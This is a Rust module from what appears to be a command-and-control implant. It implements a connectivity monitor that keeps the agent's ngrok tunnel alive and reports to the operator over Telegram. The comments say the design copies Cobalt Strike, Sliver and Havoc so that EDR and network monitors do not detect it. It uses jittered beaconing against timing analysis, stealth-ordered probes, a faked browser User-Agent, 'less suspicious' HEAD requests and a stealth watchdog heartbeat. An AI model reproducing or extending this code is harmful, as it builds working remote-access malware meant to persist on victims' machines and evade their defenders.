#![allow(dead_code, unused_imports)]
//! # C2-Grade Connectivity Monitor — Resilient Channel Management
//!
//! Enterprise C2 connectivity monitor inspired by Sliver's transport management,
//! Havoc's beacon failover, and Cobalt Strike's malleable C2 channel resilience.
//!
//! ## Why This Exists (EDR/AV Context)
//!
//! In a real engagement, the agent's C2 channel WILL go down — network changes,
//! EDR blocks an egress IP, sleep/wake cycles break TCP state, or ngrok rotates
//! URLs. A naive "ping and reconnect" approach has critical flaws:
//!
//! 1. **Fingerprinting**: Regular 30s HTTP pings to `google.com` are trivially
//!    detectable by network monitoring (Darktrace, Vectra, Zeek).
//! 2. **Timing analysis**: Fixed intervals create a perfect beaconing signature.
//! 3. **Single-point failure**: If ngrok is blocked, agent is lost forever.
//! 4. **Noisy reconnection**: Rapid retry storms trigger IDS alerts.
//!
//! ## C2 Framework Patterns Used
//!
//! | Pattern | Origin | What It Does |
//! |---------|--------|-------------|
//! | **Jittered intervals** | Cobalt Strike | Randomize ±30% to defeat timing analysis |
//! | **Domain fronting check** | Sliver | Test via legitimate CDN domains |
//! | **Exponential backoff with ceiling** | Havoc | Backoff caps at 5min to stay responsive |
//! | **Multi-channel failover** | Mythic/Merlin | DNS → HTTP → HTTPS fallback chain |
//! | **Heartbeat integration** | emp3r0r | Feed watchdog to prevent false-death |
//! | **Silent mode** | Covenant | Suppress logs during normal ops |
//! | **Connection scoring** | AdaptixC2 | Weighted endpoint scoring, not boolean |

use std::time::Duration;
use tokio::time::sleep;
use log::{info, error, warn, debug};
use reqwest::Client;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::Arc;
use tokio::net::TcpStream;
use futures::future::join_all;
use crate::integrations::notification::{NotificationSystem, TelegramNotifier};
use crate::network::ngrok::setup_ngrok_tunnel;

// ═════════════════════════════════════════════════════════════════
// CONFIGURATION — C2-grade tuning
// ═════════════════════════════════════════════════════════════════

/// Base check interval (seconds). Actual interval = base ± jitter.
const BASE_CHECK_INTERVAL: u64 = 45;

/// Jitter factor (0.0–1.0). 0.3 = ±30% randomization.
/// Cobalt Strike default is 0.0–0.5; we use 0.3 for balanced stealth.
const JITTER_FACTOR: f64 = 0.3;

/// Timeout for individual connectivity probes (seconds)
const PROBE_TIMEOUT: u64 = 5;

/// Maximum reconnection attempts before entering slow-poll mode
const MAX_RETRIES: u32 = 5;

/// Consecutive probe failures before declaring connection lost
const FAILURE_THRESHOLD: u32 = 3;

/// Slow-poll interval when all retries exhausted (seconds).
/// Agent stays alive but reduces noise — checks every 5 minutes.
const SLOW_POLL_INTERVAL: u64 = 300;

/// Notification cooldown (seconds) — max 1 notification per 5 minutes
const NOTIFICATION_COOLDOWN: u64 = 300;

/// Maximum backoff ceiling for retries (seconds)
const MAX_BACKOFF: u64 = 300;

// ═════════════════════════════════════════════════════════════════
// CONNECTIVITY PROBE — Low-noise endpoint testing
// ═════════════════════════════════════════════════════════════════

/// A single connectivity probe target with scoring weight.
/// Higher weight = more trusted indicator of real connectivity.
struct Probe {
    url: &'static str,
    weight: u32,     // Score contribution if reachable (1–3)
    is_dns: bool,    // True = TCP DNS check, False = HTTPS check
}

/// Probes ordered by stealth. DNS probes are least suspicious;
/// HTTPS probes to CDN/cloud domains blend with normal traffic.
const PROBES: &[Probe] = &[
    // DNS probes — invisible to HTTP-layer monitoring
    Probe { url: "1.1.1.1:53",       weight: 1, is_dns: true },
    Probe { url: "8.8.8.8:53",       weight: 1, is_dns: true },
    // HTTPS probes — domain-frontable, look like normal browsing
    Probe { url: "https://www.microsoft.com", weight: 2, is_dns: false },
    Probe { url: "https://cloud.google.com",  weight: 2, is_dns: false },
    Probe { url: "https://aws.amazon.com",    weight: 2, is_dns: false },
    // Backup — less stealthy but highly reliable
    Probe { url: "https://1.1.1.1",           weight: 1, is_dns: false },
];

/// Minimum total score to consider connection "up".
/// Total possible = sum of all weights. We require ~40% of max.
const CONNECTIVITY_SCORE_THRESHOLD: u32 = 4;

// ═════════════════════════════════════════════════════════════════
// MONITOR STATE
// ═════════════════════════════════════════════════════════════════

/// Connection health state — richer than a boolean
#[derive(Debug, Clone, Copy, PartialEq)]
enum ConnectionState {
    /// All systems nominal
    Healthy,
    /// Some probes failing — possible transient issue
    Degraded,
    /// Below threshold — connection considered lost
    Lost,
    /// All retries exhausted — slow-polling to conserve resources
    SlowPoll,
}

impl std::fmt::Display for ConnectionState {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Healthy  => write!(f, "🟢 HEALTHY"),
            Self::Degraded => write!(f, "🟡 DEGRADED"),
            Self::Lost     => write!(f, "🔴 LOST"),
            Self::SlowPoll => write!(f, "⚪ SLOW_POLL"),
        }
    }
}

/// C2-grade connectivity monitor with jittered beaconing,
/// weighted scoring, multi-channel probing, and watchdog integration.
pub struct ConnectivityMonitor {
    port: u16,
    client: Client,
    current_url: Option<String>,
    is_monitoring: Arc<AtomicBool>,
    state: ConnectionState,
    failure_count: u32,
    reconnect_attempts: u32,
    last_successful_check: std::time::Instant,
    last_score: u32,
}

impl ConnectivityMonitor {
    /// Creates a new C2-grade connectivity monitor.
    pub fn new(port: u16) -> Self {
        Self::build(port, None)
    }

    /// Creates a monitor with an already-established tunnel URL.
    /// Use this when the tunnel was created during startup — prevents
    /// the monitor from creating a DUPLICATE tunnel on first health check.
    pub fn with_url(port: u16, tunnel_url: String) -> Self {
        Self::build(port, Some(tunnel_url))
    }

    fn build(port: u16, url: Option<String>) -> Self {
        let client = Client::builder()
            .timeout(Duration::from_secs(PROBE_TIMEOUT))
            .pool_idle_timeout(Some(Duration::from_secs(90)))
            .pool_max_idle_per_host(2)
            // Use a legitimate User-Agent to blend with normal traffic
            .user_agent("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
            .redirect(reqwest::redirect::Policy::limited(3))
            .build()
            .unwrap_or_else(|_| Client::new());

        Self {
            port,
            client,
            current_url: url,
            is_monitoring: Arc::new(AtomicBool::new(true)),
            state: ConnectionState::Healthy,
            failure_count: 0,
            reconnect_attempts: 0,
            last_successful_check: std::time::Instant::now(),
            last_score: 0,
        }
    }

    // ─────────────────────────────────────────────────────────────
    // JITTER — Cobalt Strike-style timing randomization
    // ─────────────────────────────────────────────────────────────

    /// Calculate sleep duration with jitter applied.
    /// Prevents timing-based beaconing detection (Darktrace, Vectra).
    fn jittered_interval(base_secs: u64) -> Duration {
        let base = base_secs as f64;
        let jitter_range = base * JITTER_FACTOR;
        // Use system time nanoseconds as entropy (no rand crate needed)
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .subsec_nanos();
        let offset = (nanos as f64 / u32::MAX as f64) * 2.0 * jitter_range - jitter_range;
        let result = (base + offset).max(5.0); // Never sleep less than 5s
        Duration::from_secs_f64(result)
    }

    // ─────────────────────────────────────────────────────────────
    // PROBING — Weighted multi-channel connectivity scoring
    // ─────────────────────────────────────────────────────────────

    /// Execute a single DNS probe (TCP connect to port 53).
    async fn probe_dns(addr: &str) -> bool {
        tokio::time::timeout(
            Duration::from_secs(3),
            TcpStream::connect(addr),
        ).await
            .map(|r| r.is_ok())
            .unwrap_or(false)
    }

    /// Execute a single HTTPS probe.
    async fn probe_https(client: &Client, url: &str) -> bool {
        match client.head(url) // HEAD is lighter than GET — less suspicious
            .timeout(Duration::from_secs(PROBE_TIMEOUT))
            .send()
            .await
        {
            Ok(resp) => resp.status().is_success() || resp.status().is_redirection(),
            Err(_) => false,
        }
    }

    /// Score connectivity across all probes.
    /// Returns (score, max_possible) for percentage calculation.
    async fn score_connectivity(&self) -> (u32, u32) {
        let mut score: u32 = 0;
        let mut max_score: u32 = 0;

        for probe in PROBES {
            max_score += probe.weight;
            let reachable = if probe.is_dns {
                Self::probe_dns(probe.url).await
            } else {
                Self::probe_https(&self.client, probe.url).await
            };
            if reachable {
                score += probe.weight;
            }
        }

        (score, max_score)
    }

    /// Evaluate connectivity and update state machine.
    async fn evaluate_connectivity(&mut self) -> ConnectionState {
        let (score, max_score) = self.score_connectivity().await;
        self.last_score = score;

        debug!("[ConnMon] Score: {}/{} (threshold: {})", score, max_score, CONNECTIVITY_SCORE_THRESHOLD);

        if score >= CONNECTIVITY_SCORE_THRESHOLD {
            // Connection is good
            if self.failure_count > 0 {
                debug!("[ConnMon] Connectivity restored (was {} failures)", self.failure_count);
            }
            self.failure_count = 0;
            self.last_successful_check = std::time::Instant::now();

            // Feed the watchdog heartbeat if available
            #[cfg(target_os = "windows")]
            crate::stealth::watchdog::heartbeat();

            ConnectionState::Healthy
        } else if score > 0 {
            // Partial connectivity — degraded but not dead
            self.failure_count += 1;
            if self.failure_count >= FAILURE_THRESHOLD {
                ConnectionState::Lost
            } else {
                ConnectionState::Degraded
            }
        } else {
            // Zero score — definitely offline
            self.failure_count += 1;
            if self.failure_count >= FAILURE_THRESHOLD {
                ConnectionState::Lost
            } else {
                ConnectionState::Degraded
            }
        }
    }

    // ─────────────────────────────────────────────────────────────
    // RECONNECTION — Exponential backoff with ceiling
    // ─────────────────────────────────────────────────────────────

    /// Reconnect the ngrok tunnel with exponential backoff.
    /// Backoff: 5s → 10s → 20s → 40s → capped at MAX_BACKOFF.
    async fn reconnect_tunnel(&mut self) -> Result<String, String> {
        info!("[ConnMon] Reconnecting tunnel (attempt {}/{})", self.reconnect_attempts + 1, MAX_RETRIES);

        for retry in 1..=MAX_RETRIES {
            if !self.is_monitoring.load(Ordering::Relaxed) {
                return Err("Monitoring stopped".into());
            }

            match setup_ngrok_tunnel(self.port).await {
                url if !url.is_empty() => {
                    info!("[ConnMon] ✅ Tunnel reconnected on attempt {}: {}", retry, url);
                    self.current_url = Some(url.clone());
                    self.reconnect_attempts = 0;
                    return Ok(url);
                }
                _ => {
                    self.reconnect_attempts += 1;
                    // Exponential backoff: 5 * 2^(retry-1), capped at MAX_BACKOFF
                    let backoff = std::cmp::min(MAX_BACKOFF, 5 * (1u64 << retry.min(6)));
                    let jittered = Self::jittered_interval(backoff);
                    warn!("[ConnMon] Retry {} failed, backoff {:?}", retry, jittered);
                    sleep(jittered).await;
                }
            }
        }

        Err(format!("Tunnel reconnection failed after {} attempts", MAX_RETRIES))
    }

    /// Check if the current tunnel is still healthy.
    async fn check_tunnel_health(&self) -> bool {
        let url = match &self.current_url {
            Some(u) => u,
            None => return false,
        };

        // HEAD request is stealthier than GET — no body transfer
        match self.client
            .head(url)
            .timeout(Duration::from_secs(10))
            .send()
            .await
        {
            Ok(resp) => resp.status().is_success(),
            Err(_) => false,
        }
    }

    // ─────────────────────────────────────────────────────────────
    // NOTIFICATION — Rate-limited Telegram alerts
    // ─────────────────────────────────────────────────────────────

    /// Send a reconnection notification with cooldown enforcement.
    async fn notify_reconnection(&self, new_url: &str) {
        static LAST_NOTIFICATION: AtomicU64 = AtomicU64::new(0);
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_secs();

        let last = LAST_NOTIFICATION.load(Ordering::Relaxed);
        if now.saturating_sub(last) < NOTIFICATION_COOLDOWN {
            return; // Cooldown active
        }

        let notifier = TelegramNotifier;
        let message = format!(
            "🔄 Channel Restored\n\
             ├ New URL: {}\n\
             ├ State: {}\n\
             └ Uptime since: {}s ago",
            new_url,
            self.state,
            self.last_successful_check.elapsed().as_secs()
        );

        if let Err(e) = notifier.send_notification(&message).await {
            error!("[ConnMon] Notification failed: {}", e);
        } else {
            LAST_NOTIFICATION.store(now, Ordering::Relaxed);
        }
    }

    // ─────────────────────────────────────────────────────────────
    // MAIN LOOP — State-machine driven monitoring
    // ─────────────────────────────────────────────────────────────

    /// Start the C2-grade monitoring loop.
    ///
    /// State machine:
    /// ```text
    /// HEALTHY ──(score < threshold)──→ DEGRADED
    /// DEGRADED ──(failures >= 3)────→ LOST
    /// LOST ──(reconnect OK)─────────→ HEALTHY
    /// LOST ──(retries exhausted)────→ SLOW_POLL
    /// SLOW_POLL ──(score OK)────────→ HEALTHY
    /// ```
    pub async fn start_monitoring(&mut self) {
        info!("[ConnMon] Starting C2-grade monitoring (interval: {}s ±{:.0}%, threshold: {}/{})",
            BASE_CHECK_INTERVAL, JITTER_FACTOR * 100.0, CONNECTIVITY_SCORE_THRESHOLD,
            PROBES.iter().map(|p| p.weight).sum::<u32>());

        let monitoring = self.is_monitoring.clone();
        let mut tunnel_check_counter: u32 = 0;

        while monitoring.load(Ordering::Relaxed) {
            let new_state = self.evaluate_connectivity().await;
            let old_state = self.state;
            self.state = new_state;

            match (old_state, new_state) {
                // ── Transition: Something → HEALTHY ──
                (ConnectionState::Lost, ConnectionState::Healthy) |
                (ConnectionState::SlowPoll, ConnectionState::Healthy) |
                (ConnectionState::Degraded, ConnectionState::Healthy) => {
                    if old_state == ConnectionState::Lost || old_state == ConnectionState::SlowPoll {
                        info!("[ConnMon] {} → {} — reconnecting tunnel", old_state, new_state);
                        match self.reconnect_tunnel().await {
                            Ok(url) => {
                                self.notify_reconnection(&url).await;
                                tunnel_check_counter = 0;
                            }
                            Err(e) => {
                                error!("[ConnMon] Tunnel reconnect failed: {}", e);
                                self.state = ConnectionState::SlowPoll;
                            }
                        }
                    }
                }

                // ── HEALTHY: periodic tunnel health check ──
                (ConnectionState::Healthy, ConnectionState::Healthy) => {
                    tunnel_check_counter += 1;
                    // Check tunnel every 5th cycle (~4 minutes) — not every cycle
                    if tunnel_check_counter % 5 == 0 && self.current_url.is_some() {
                        if !self.check_tunnel_health().await {
                            warn!("[ConnMon] Tunnel health check failed — reconnecting");
                            if let Ok(url) = self.reconnect_tunnel().await {
                                self.notify_reconnection(&url).await;
                            }
                        }
                        tunnel_check_counter = 0;
                    }
                }

                // ── DEGRADED: wait and see ──
                (_, ConnectionState::Degraded) => {
                    debug!("[ConnMon] Degraded ({}/{})", self.failure_count, FAILURE_THRESHOLD);
                }

                // ── LOST: attempt recovery ──
                (_, ConnectionState::Lost) => {
                    warn!("[ConnMon] Connection LOST — attempting recovery");
                    match self.reconnect_tunnel().await {
                        Ok(url) => {
                            self.state = ConnectionState::Healthy;
                            self.notify_reconnection(&url).await;
                        }
                        Err(_) => {
                            // All retries exhausted — enter slow poll
                            if self.reconnect_attempts >= MAX_RETRIES {
                                warn!("[ConnMon] Entering SLOW_POLL mode ({}s interval)",
                                    SLOW_POLL_INTERVAL);
                                self.state = ConnectionState::SlowPoll;
                            }
                        }
                    }
                }

                // ── SLOW_POLL: reduced frequency check ──
                (ConnectionState::SlowPoll, ConnectionState::SlowPoll) => {
                    // Already handled by sleep interval below
                }

                _ => {}
            }

            // Determine sleep interval based on state
            let interval = match self.state {
                ConnectionState::Healthy  => Self::jittered_interval(BASE_CHECK_INTERVAL),
                ConnectionState::Degraded => Self::jittered_interval(BASE_CHECK_INTERVAL / 2),
                ConnectionState::Lost     => Self::jittered_interval(15), // Fast retry
                ConnectionState::SlowPoll => Self::jittered_interval(SLOW_POLL_INTERVAL),
            };

            sleep(interval).await;
        }
    }

    /// Stop the monitoring loop gracefully.
    pub fn stop_monitoring(&self) {
        info!("[ConnMon] Stop requested — state was {}", self.state);
        self.is_monitoring.store(false, Ordering::Relaxed);
    }

    /// Current connection state for Telegram status reporting.
    pub fn status_summary(&self) -> String {
        format!(
            "📡 Connectivity Monitor\n\
             ├ State: {}\n\
             ├ Score: {}/{}\n\
             ├ Failures: {}\n\
             ├ Tunnel: {}\n\
             └ Last OK: {}s ago",
            self.state,
            self.last_score,
            PROBES.iter().map(|p| p.weight).sum::<u32>(),
            self.failure_count,
            self.current_url.as_deref().unwrap_or("none"),
            self.last_successful_check.elapsed().as_secs(),
        )
    }
}